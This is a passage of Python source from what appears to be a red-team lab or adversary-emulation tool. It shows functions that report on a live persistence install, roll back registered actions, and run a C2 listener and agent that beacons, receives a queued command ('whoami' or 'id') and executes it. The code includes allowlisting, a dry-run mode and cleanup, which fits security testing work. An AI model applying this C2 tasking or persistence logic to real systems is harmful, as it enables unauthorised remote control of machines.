        + ("installed live under allowlisted root; cleanup registered."
           if o["status"] == "installed" else
           "planned (dry-run) or already present."),
        confidence="LIKELY" if o["status"] == "installed" else "INFO",
        evidence=json.dumps(o), file_path=o["path"], **o)
        for o in outcomes]
    return ScanResult(scanner_name="live_persistence",
                      description="Live persistence install (cleanup registered)",
                      findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "outcomes": outcomes,
                                "cleanup": ctx.cleanup.to_dict()})


def _cleanup_result(ctx: LiveContext) -> ScanResult:
    outcomes = ctx.rollback()
    findings = [_finding(
        Severity.INFO, "Live cleanup rollback",
        f"{len(outcomes)} registered inverse(s) "
        + ("planned (dry-run)." if ctx.dry_run else "applied."),
        confidence="INFO", evidence=json.dumps(outcomes))]
    return ScanResult(scanner_name="live_cleanup",
                      description="Rollback of registered live actions",
                      findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "outcomes": outcomes,
                                "cleanup": ctx.cleanup.to_dict()})


def _c2_result(settings: Any, ctx: LiveContext) -> ScanResult:
    host = getattr(settings, "live_c2_host", "") or "127.0.0.1"
    listener = C2Listener(
        ctx, host=host,
        port=int(getattr(settings, "live_c2_port", 0) or 0),
        token=getattr(settings, "live_c2_token", "") or "")
    url = listener.start()
    findings: List[Finding] = []
    agent_result: Dict[str, Any] = {}
    try:
        if not ctx.dry_run:
            agent = C2Agent(
                ctx, url,
                agent_id=getattr(settings, "live_c2_agent_id", "")
                or "lab-agent",
                token=listener.token,
                interval=float(getattr(settings, "beacon_interval", 0.05)
                               or 0.05),
                jitter=float(getattr(settings, "beacon_jitter", 0.0) or 0.0))
            command = getattr(settings, "live_command", "") or \
                ("whoami" if os.name == "nt" else "id")
            listener.queue_task(agent.agent_id, command)
            agent_result = agent.run(cycles=2)
            findings.append(_finding(
                Severity.HIGH, "Lab C2 tasking completed live",
                "Allowlisted lab agent beaconed, received a task, "
                "executed it and returned results.",
                evidence=json.dumps(
                    {"agent": agent_result,
                     "results": listener.results}, default=str),
                url=url))
    finally:
        listener.stop()
    return ScanResult(scanner_name="live_c2",
                      description="Lab C2 listener + agent (allowlisted)",
                      findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "listener": listener.to_dict(),
                                "agent": agent_result})
